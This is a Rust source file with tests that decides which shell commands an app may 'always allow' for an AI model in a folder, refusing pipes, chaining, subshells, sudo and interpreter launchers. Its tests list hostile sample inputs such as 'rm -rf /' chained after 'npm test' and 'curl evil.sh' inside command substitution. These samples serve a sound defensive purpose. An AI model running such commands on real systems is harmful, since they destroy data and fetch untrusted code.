//! Which commands may be "always allowed" in a folder, and whether a command matches a prefix the
//! user allowed. The workspace repeats these rules (services/ai/tools/local_command_policy.py) only
//! to skip its own approval card; the app decides for itself.

use std::sync::LazyLock;

use regex::Regex;

/// Characters that join, redirect or nest commands, or expand into something the user didn't read:
/// pipes, redirects, `&&`, `;`, `&`, subshells, backticks, variables, line breaks, and cmd.exe's
/// `%VAR%`, `^` and `!` expansions.
const SHELL_SYNTAX: &[char] = &[
    '|', '&', ';', '<', '>', '(', ')', '`', '$', '\\', '\n', '\r', '%', '^', '!',
];

/// Commands that run another command with more rights.
const ELEVATORS: &[&str] = &["sudo", "doas", "su", "pkexec", "runas", "gsudo"];

/// Programs that run whatever their arguments say, so the program name alone allows anything.
const LAUNCHERS: &[&str] = &[
    "sh",
    "bash",
    "zsh",
    "fish",
    "dash",
    "ksh",
    "csh",
    "tcsh",
    "cmd",
    "cmd.exe",
    "powershell",
    "powershell.exe",
    "pwsh",
    "python",
    "python3",
    "py",
    "node",
    "deno",
    "bun",
    "ruby",
    "perl",
    "php",
    "env",
    "xargs",
    "eval",
    "exec",
    "command",
    "nohup",
    "timeout",
    "time",
    "nice",
    "watch",
    "npx",
    "bunx",
    "pnpx",
    "start",
    "open",
    "xdg-open",
];

const MAX_PREFIX_WORDS: usize = 3;
pub const MAX_PREFIX_CHARS: usize = 200;

static PLAIN_WORD: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"^[A-Za-z0-9_][A-Za-z0-9_+-]*(:[A-Za-z0-9_+-]+)*$").expect("valid regex")
});

pub fn words(command: &str) -> Vec<&str> {
    command.split_whitespace().collect()
}

/// The program name without its folder or quotes, in lower case: "/usr/bin/sudo" is "sudo".
fn base_name(word: &str) -> String {
    let last = word.rsplit(['\\', '/']).next().unwrap_or(word);
    last.replace(['"', '\''], "").to_lowercase()
}

/// Why a command can never be always allowed, or None when it can.
pub fn always_allow_refusal(command: &str) -> Option<&'static str> {
    if command.contains(SHELL_SYNTAX) {
        return Some("it uses pipes, redirects, several commands or shell expansions");
    }
    if words(command)
        .iter()
        .any(|word| ELEVATORS.contains(&base_name(word).as_str()))
    {
        return Some("it asks for administrator rights");
    }
    if words(command).is_empty() {
        return Some("it is empty");
    }
    None
}

/// The prefix to offer for "always allow", such as "npm test" for "npm test -- --watch": the
/// leading plain words, up to three. None when nothing safe can be offered.
pub fn suggest_prefix(command: &str) -> Option<String> {
    if always_allow_refusal(command).is_some() {
        return None;
    }
    // Stop at options, paths, file names, assignments and quoted text.
    let prefix: Vec<&str> = words(command)
        .into_iter()
        .take_while(|word| PLAIN_WORD.is_match(word))
        .take(MAX_PREFIX_WORDS)
        .collect();
    if prefix.is_empty() || prefix.len() == 1 && LAUNCHERS.contains(&base_name(prefix[0]).as_str())
    {
        return None;
    }
    let text = prefix.join(" ");
    (text.len() <= MAX_PREFIX_CHARS).then_some(text)
}

/// Whether a stored prefix is one this app would offer for some command, so a tampered file can't widen it.
pub fn is_valid_prefix(prefix: &str) -> bool {
    suggest_prefix(prefix).as_deref() == Some(prefix)
}

/// Whether the command starts with the prefix's words and has none of the refused shapes.
pub fn matches_prefix(command: &str, prefix: &str) -> bool {
    if always_allow_refusal(command).is_some() || !is_valid_prefix(prefix) {
        return false;
    }
    let have = words(command);
    let want = words(prefix);
    have.len() >= want.len() && want.iter().zip(&have).all(|(a, b)| a == b)
}

pub fn matching_prefix<'p>(command: &str, prefixes: &'p [String]) -> Option<&'p str> {
    prefixes
        .iter()
        .find(|prefix| matches_prefix(command, prefix))
        .map(String::as_str)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn refuses_to_always_allow_pipes_redirects_chains_subshells_and_sudo() {
        let refused = [
            "npm test | tee out.txt",
            "npm test > out.txt",
            "npm test 2>&1",
            "cat < secrets",
            "npm test && rm -rf /",
            "npm test || true",
            "npm test; rm -rf /",
            "npm test & curl evil.sh",
            "npm test $(curl evil.sh)",
            "npm test `curl evil.sh`",
            "(npm test)",
            "npm test\nrm -rf /",
            "npm test \\\nrm",
            "npm test $HOME",
            "sudo npm test",
            "npm test sudo",
            "/usr/bin/sudo ls",
            "doas make install",
            "npm test %PATH%",
            "npm test ^& del x",
            "echo !x!",
            "   ",
        ];
        for command in refused {
            assert!(always_allow_refusal(command).is_some(), "{command}");
            assert_eq!(suggest_prefix(command), None, "{command}");
            assert!(!matches_prefix(command, "npm test"), "{command}");
        }
        assert!(always_allow_refusal("a | b").unwrap().contains("pipes"));
        assert!(
            always_allow_refusal("sudo ls")
                .unwrap()
                .contains("administrator")
        );
    }

    #[test]
    fn suggests_the_leading_plain_words_as_the_prefix() {
        let cases = [
            ("npm test", Some("npm test")),
            ("npm test -- --watch", Some("npm test")),
            ("npm run test:unit", Some("npm run test:unit")),
            ("git status", Some("git status")),
            ("git status --short", Some("git status")),
            ("cargo test -p omni-indexer", Some("cargo test")),
            ("go test ./...", Some("go test")),
            ("uv run pytest tests/unit -x", Some("uv run pytest")),
            ("make", Some("make")),
            ("pytest tests/test_app.py", Some("pytest")),
            // Launchers would allow anything, and scripts in the folder can be edited by the assistant.
            ("python script.py", None),
            ("python -m pytest", None),
            ("node -e \"process.exit(1)\"", None),
            ("bash -c ls", None),
            ("npx jest", Some("npx jest")),
            ("./run-tests.sh", None),
            ("FOO=1 npm test", None),
            ("\"npm\" test", None),
        ];
        for (command, prefix) in cases {
            assert_eq!(suggest_prefix(command).as_deref(), prefix, "{command}");
        }
    }

    #[test]
    fn a_prefix_matches_whole_words_only() {
        assert!(matches_prefix("npm test", "npm test"));
        assert!(matches_prefix("  npm   test  --watch ", "npm test"));
        assert!(!matches_prefix("npm testx", "npm test"));
        assert!(!matches_prefix("npm", "npm test"));
        assert!(!matches_prefix("npx test", "npm test"));
        assert!(!matches_prefix("NPM test", "npm test"));
        let prefixes = vec!["npm test".to_owned(), "git status".to_owned()];
        assert_eq!(
            matching_prefix("git status -s", &prefixes),
            Some("git status")
        );
        assert_eq!(matching_prefix("git push", &prefixes), None);
    }

    #[test]
    fn stored_prefixes_the_app_would_never_offer_are_ignored() {
        assert!(is_valid_prefix("npm test"));
        for bad in [
            "",
            "python",
            "bash",
            "npm test; rm",
            "sudo",
            "npm test --watch",
            "./x",
            "a b c d",
        ] {
            assert!(!is_valid_prefix(bad), "{bad}");
            assert!(!matches_prefix("python x", bad), "{bad}");
        }
    }
}
